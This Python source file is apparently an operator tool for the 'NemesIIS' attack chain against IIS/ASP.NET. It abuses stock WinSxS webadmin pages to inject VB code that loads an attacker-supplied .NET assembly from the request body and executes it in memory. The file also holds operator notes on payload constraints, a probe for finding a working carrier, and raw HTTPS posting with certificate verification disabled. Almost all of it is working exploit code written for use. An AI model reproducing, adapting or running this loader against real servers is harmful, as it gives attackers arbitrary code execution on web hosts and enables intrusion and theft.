#!/usr/bin/env python3

# PAYLOAD / OPERATION NOTES
#
# - Entry-point mode is for managed .NET Framework PE files.  Native executables,
#   .NET single-file/native hosts, and mixed-mode assemblies are not supported by
#   Assembly.Load(byte[]).  Dependencies must already be in the app pool/GAC or
#   be embedded/self-resolved by the payload; there is no adjacent DLL probing.
# - On Windows ARM64 use an AnyCPU, IL-only payload without 32BITREQUIRED, or a
#   managed ARM64 build.  Do not submit x86/x64-only IL or native dependencies.
#   loader_bridge.b64 is AnyCPU IL-only (PE32, CorFlags=ILONLY).
# - The entry-point bridge accepts both Main() and Main(string[]), captures
#   Console.Out/Console.Error, and writes them to the HTTP response.  Use
#   repeatable --arg to preserve whitespace inside one argument.  --args is the
#   shorter whitespace-splitting convenience form.
# - Entry-point bodies are: embedded bridge + supplied PE + uint32 PE byte count.
#   The bridge adds 5,124 bytes to Content-Length.  ASP.NET normally limits a
#   request to 4 MiB; --max-body is only a client guard and cannot raise IIS or
#   ASP.NET limits.
# - The bridge and supplied assembly remain loaded in the ASP.NET AppDomain until
#   the app pool recycles.  This compact exploit integration does not reproduce
#   Loader.aspx's child-AppDomain unload or long-running session worker modes.
# - Console redirection is process-global from the payload's perspective.  Avoid
#   concurrent entry-point runs in the same app pool if their outputs must not
#   interleave.
# - --type/--method is a smaller direct path for a public parameterless instance
#   or static method.  It does not use the bridge, capture Console, or pass argv;
#   that payload should use HttpContext.Current when it needs HTTP input/output.
# - The execution-oracle preflight performs no operator payload action.  After a
#   profile is found, one POST invokes the payload.  Pin --winsxs-component and
#   --multidots and use --no-verify when exactly one request is required.
# - TLS certificate verification is intentionally disabled by the raw HTTPS
#   transport.  A payload can still cause any process, file, or network effects
#   permitted to the IIS application-pool identity.

"""NemesIIS stock-page chain plus an ASPX-style in-memory assembly loader.

The managed PE is carried in the raw HTTP request body.  The injected VB reads
that body, calls Assembly.Load(byte[]), invokes either the assembly entry point
or a public parameterless method, and ends the response.  Nothing is written to
the target web root or target disk by this stage.

Examples:
  ./nemesiis-loader.py http://10.211.55.13 payload.exe
  ./nemesiis-loader.py --type Stage.Loader --method Run \
      http://10.211.55.13 payload.dll
"""

import argparse
import base64
import random
import re
import socket
import ssl
import string
import struct
import sys
import urllib.parse
from pathlib import Path

import nemesiis


def quoted_type(value):
    """Render a CLR type name as a VB string with the compiler-breakout quote."""
    if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_.+]{0,80}", value):
        raise ValueError("type names may contain letters, digits, underscore, dot, or plus")
    return nemesiis.SMART + value + nemesiis.SMART


def method_identifier(value):
    if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]{0,80}", value):
        raise ValueError("method names may contain only letters, digits, and underscore")
    return value


def loader_lines(type_name=None, method_name=None, static=False, entry_args=False):
    """Build a compact Loader.aspx-equivalent stage within the stock segment limit."""
    if type_name is None:
        # Body = loader bridge + operator assembly + little-endian assembly size.
        # Assembly.Load accepts the bridge PE's trailing overlay; Run extracts the
        # operator assembly, captures its console streams, and invokes Main.
        return [
            "Dim c=HttpContext.Current,b=c.Request.BinaryRead(c.Request.ContentLength)",
            "Reflection.Assembly.Load(b).CreateInstance(" + nemesiis.SMART + "N"
            + nemesiis.SMART + ").Run(c,b):c.Response.End",
        ]

    load = "Reflection.Assembly.Load(c.Request.BinaryRead(c.Request.ContentLength))"
    if static:
        call = (load + ".GetType(" + quoted_type(type_name) + ").GetMethod("
                + nemesiis.SMART + method_identifier(method_name) + nemesiis.SMART
                + ").Invoke(0,0)")
    else:
        # Assembly.CreateInstance returns Object, so VB emits a compact late-bound
        # call while the operator can still choose the concrete CLR type.
        call = (load + ".CreateInstance(" + quoted_type(type_name) + ")."
                + method_identifier(method_name) + "()")
    # The stock page normally dies while normalizing path info after the static
    # initializer. Response.End is therefore both an output channel for payloads
    # that write HttpContext.Current.Response and a direct success discriminator.
    return ["Dim c=HttpContext.Current", call + ":c.Response.End"]


def raw_post(parsed, target, body, timeout, extra_headers=None):
    """POST a byte-exact body while preserving the vulnerable request target."""
    if parsed.hostname is None:
        raise ValueError("target has no hostname")
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    sock = socket.create_connection((parsed.hostname, port), timeout=timeout)
    sock.settimeout(timeout)
    if parsed.scheme == "https":
        sock = ssl._create_unverified_context().wrap_socket(
            sock, server_hostname=parsed.hostname)

    host = parsed.hostname if parsed.port is None else f"{parsed.hostname}:{parsed.port}"
    lines = [
        f"POST {target} HTTP/1.1",
        f"Host: {host}",
        "Content-Type: application/octet-stream",
        f"Content-Length: {len(body)}",
        "Connection: close",
    ]
    for name, value in (extra_headers or {}).items():
        if not re.fullmatch(r"[A-Za-z0-9-]{1,64}", name) or any(c in value for c in "\r\n"):
            raise ValueError("invalid HTTP header")
        lines.append(f"{name}: {value}")
    wire_head = ("\r\n".join(lines) + "\r\n\r\n").encode("latin1")
    sock.sendall(wire_head)
    sock.sendall(body)
    out = bytearray()
    try:
        while True:
            block = sock.recv(65536)
            if not block:
                break
            out.extend(block)
    except socket.timeout:
        pass
    finally:
        sock.close()
    return nemesiis.Response(bytes(out)), wire_head


def verify_profile(parsed, components, multidots, retries, timeout, print_request):
    print(f"[*] probing {len(components)} stock components across "
          f"{','.join(map(str, multidots))} multi-dot profiles...")
    for component in components:
        for depth in multidots:
            for attempt in range(1, max(1, retries) + 1):
                nonce = "V" + "".join(random.choice(string.ascii_uppercase + string.digits)
                                       for _ in range(9))
                try:
                    response, path = nemesiis.send_stock_request(
                        parsed, component, nemesiis.stock_check_lines(nonce), timeout,
                        print_request, depth)
                    executed = response.headers.get("x-nemesiis") == nonce
                    status = response.status
                except (OSError, ValueError) as error:
                    print(f"      {component} dots={depth} try={attempt}: "
                          f"{type(error).__name__}")
                    status, executed = 0, False
                if executed:
                    print(f"[+] executing carrier: {component} (multidots={depth})")
                    return component, depth
                if status == 404 or status not in (0, 400, 414, 500, 502, 503, 504):
                    break
    raise RuntimeError("stock carrier did not execute; check the WinSxS corpus or patch state")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("target", help="website origin, e.g. http://10.211.55.13")
    parser.add_argument("assembly", help="local managed .NET DLL or EXE")
    parser.add_argument("--type", dest="type_name",
                        help="public type to instantiate; omit to invoke the assembly entry point")
    parser.add_argument("--method", default="Run",
                        help="public parameterless method used with --type (default: Run)")
    parser.add_argument("--args", dest="entry_args",
                        help="entry-point argv, split on whitespace (incompatible with --type)")
    parser.add_argument("--arg", dest="individual_args", action="append",
                        help="one entry-point argument; repeatable and preserves whitespace")
    parser.add_argument("--static", action="store_true",
                        help="invoke the named method as static rather than instantiating --type")
    parser.add_argument("--winsxs-component", action="append",
                        help="aspnet_webadmin directory to try (repeatable)")
    parser.add_argument("--winsxs-list",
                        default=str(Path(__file__).with_name("winsxs_list.txt")))
    parser.add_argument("--multidots", action="append", type=int,
                        help="physical-root profile to try (repeatable)")
    parser.add_argument("--retries", type=int, default=3)
    parser.add_argument("--timeout", type=float, default=15.0)
    parser.add_argument("--no-verify", action="store_true",
                        help="skip the execution-oracle preflight and use the first profile")
    parser.add_argument("--max-body", type=int, default=4 * 1024 * 1024,
                        help="local body-size guard; default matches ASP.NET's 4 MiB default")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--print-request", action="store_true")
    args = parser.parse_args()

    parsed = urllib.parse.urlsplit(args.target)
    if parsed.scheme not in {"http", "https"} or not parsed.hostname:
        parser.error("target must be an http(s) website origin")
    if nemesiis.normalize_root(parsed.path or "/"):
        parser.error("stock mode targets the website origin, not a page URL")
    if args.static and not args.type_name:
        parser.error("--static requires --type")
    if (args.entry_args is not None or args.individual_args) and args.type_name:
        parser.error("--args/--arg are for entry-point invocation and cannot be combined with --type")
    if args.entry_args is not None and args.individual_args:
        parser.error("choose --args or repeatable --arg, not both")
    if args.entry_args is not None and not args.entry_args.strip():
        parser.error("--args cannot be empty")
    if args.entry_args is not None and any(c in args.entry_args for c in "\r\n"):
        parser.error("--args cannot contain CR or LF")

    try:
        body = Path(args.assembly).read_bytes()
    except OSError as error:
        parser.error(f"cannot read assembly: {error}")
    if body[:2] != b"MZ":
        parser.error("assembly does not begin with an MZ header")
    if len(body) > args.max_body:
        parser.error(f"assembly is {len(body)} bytes; exceeds --max-body {args.max_body}")

    try:
        lines = loader_lines(args.type_name, args.method, args.static, args.entry_args is not None)
        # Validate the exact loader against a placeholder profile before requests.
        components = (args.winsxs_component or
                      nemesiis.load_winsxs_components(args.winsxs_list))
        depths = args.multidots or list(nemesiis.DEFAULT_MULTIDOT_COUNTS)
        preview = nemesiis.stock_carrier_path(
            nemesiis.stock_payload(lines), components[0], depths[0])
    except ValueError as error:
        parser.error(str(error))

    if args.individual_args:
        argv = args.individual_args
    elif args.entry_args is not None:
        argv = args.entry_args.split()
    else:
        argv = []

    if args.type_name is None:
        try:
            bridge = base64.b64decode(
                Path(__file__).with_name("loader_bridge.b64").read_text().strip(), validate=True)
        except (OSError, ValueError) as error:
            parser.error(f"cannot read embedded loader bridge: {error}")
        body = bridge + body + struct.pack("<I", len(body))
        if len(body) > args.max_body:
            parser.error(f"combined loader body is {len(body)} bytes; exceeds --max-body")

    mode = (("entry point with argv" if argv else "entry point")
            if args.type_name is None else
            (("static " if args.static else "instance ") + args.type_name + "." + args.method))
    print(f"[*] loader={mode}; VB component={len(nemesiis.stock_payload(lines))}/250; "
          f"body={len(body)} bytes")
    if args.dry_run:
        if args.print_request:
            print("POST " + preview + " HTTP/1.1")
            print(f"Content-Length: {len(body)}")
        return 0

    if args.no_verify:
        component, depth = components[0], depths[0]
        print(f"[!] unverified profile: {component} (multidots={depth})")
    else:
        try:
            component, depth = verify_profile(
                parsed, components, depths, args.retries, args.timeout, args.print_request)
        except RuntimeError as error:
            parser.error(str(error))

    payload = nemesiis.stock_payload(lines)
    path = nemesiis.stock_carrier_path(payload, component, depth)
    if args.print_request:
        print("POST " + path + " HTTP/1.1")
        print(f"Content-Type: application/octet-stream\nContent-Length: {len(body)}\n")
        if argv:
            print(f"A: <base64 of {len(argv)} argv values>")
    try:
        headers = ({"A": base64.b64encode("\n".join(argv).encode()).decode()}
                   if argv else None)
        response, _ = raw_post(parsed, path, body, args.timeout, headers)
    except OSError as error:
        print(f"[-] loader request failed: {error}")
        return 1

    output = response.text()
    if output:
        print(output, end="" if output.endswith("\n") else "\n")
    if response.status == 200 and not output.startswith("ERR ") and "\n---ERR---\n" not in output:
        print("[+] managed assembly loaded and invocation returned through the stock carrier")
        return 0
    print(f"[-] loader returned HTTP {response.status}; the assembly or invocation contract failed")
    return 1


if __name__ == "__main__":
    sys.exit(main())
